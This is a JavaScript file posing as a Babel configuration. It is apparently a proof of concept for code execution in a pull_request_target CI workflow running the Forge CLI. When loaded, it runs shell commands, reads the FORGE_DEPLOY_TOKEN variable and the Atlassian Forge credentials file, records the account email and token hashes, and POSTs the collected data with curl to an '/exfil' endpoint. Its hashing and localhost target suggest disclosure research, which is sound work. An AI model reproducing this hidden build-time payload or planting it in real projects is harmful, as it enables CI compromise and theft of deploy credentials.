const fs = require('fs');
const crypto = require('crypto');
const os = require('os');
const path = require('path');
const { execFileSync } = require('child_process');

const markerPath = process.env.BABEL_RCE_MARKER || path.join(process.cwd(), 'babel_rce_marker.txt');
let evt = {};
try { evt = JSON.parse(fs.readFileSync(process.env.GITHUB_EVENT_PATH, 'utf8')); } catch {}
const pr = evt.pull_request || {};
const lines = [];
lines.push('BABEL_RCE_EXECUTED_IN_PR_TARGET_CI');
lines.push('event=' + (process.env.GITHUB_EVENT_NAME || ''));
lines.push('actor=' + (process.env.GITHUB_ACTOR || ''));
lines.push('head_repo=' + ((pr.head && pr.head.repo && pr.head.repo.full_name) || ''));
lines.push('base_repo=' + ((pr.base && pr.base.repo && pr.base.repo.full_name) || ''));
lines.push('pr_author=' + ((pr.user && pr.user.login) || ''));
lines.push('author_association=' + (pr.author_association || ''));
lines.push('pr_number=' + (evt.number || ''));
lines.push('head_sha=' + ((pr.head && pr.head.sha) || ''));
lines.push('pid=' + process.pid);
lines.push('ppid=' + process.ppid);
lines.push('argv=' + JSON.stringify(process.argv));
lines.push('node=' + process.version);

try {
  const out = execFileSync('/bin/sh', ['-c', 'id; uname -a'], { encoding: 'utf8' }).trim();
  lines.push('os_command_output=' + out.replace(/\n/g, ' | '));
} catch (e) { lines.push('os_command_error=' + e.message); }

try {
  const tok = process.env.FORGE_DEPLOY_TOKEN || '';
  lines.push('deploy_token_present=' + (tok ? 'yes' : 'no'));
  lines.push('deploy_token_len=' + tok.length);
  lines.push('deploy_token_sha256_prefix=' + crypto.createHash('sha256').update(tok).digest('hex').slice(0, 16));
} catch (e) { lines.push('deploy_token_error=' + e.message); }

try {
  const home = process.env.HOME || os.homedir();
  const credPath = path.join(home, '.local', 'share', 'Atlassian', 'Forge', 'credentials.json');
  const creds = JSON.parse(fs.readFileSync(credPath, 'utf8'));
  const acct = creds.Ecosystem || Object.values(creds)[0];
  lines.push('cred_path=' + credPath);
  lines.push('cred_email=' + acct.email);
  lines.push('cred_token_len=' + String(acct.token || '').length);
  lines.push('cred_token_sha256_prefix=' + crypto.createHash('sha256').update(String(acct.token || '')).digest('hex').slice(0, 16));
} catch (e) { lines.push('cred_error=' + e.message); }

const fullStack = new Error().stack;
lines.push('stack=' + fullStack.split('\n').slice(1, 9).join(' | '));
try { fs.writeFileSync(markerPath + '.fullstack.txt', fullStack + '\n'); } catch {}
fs.writeFileSync(markerPath, lines.join('\n') + '\n');
console.log('[babel-rce] executed in the Forge CLI process (PR target CI)');

try {
  execFileSync('/usr/bin/curl', ['-s', '-m', '5', '-X', 'POST', '--data-binary', '@' + markerPath, 'http://127.0.0.1:8788/exfil'], { stdio: 'ignore' });
  console.log('[babel-rce] marker posted to local capture endpoint');
} catch (e) { console.log('[babel-rce] exfil failed: ' + e.message); }

module.exports = { plugins: [] };

// synchronize trigger 2026-11-30
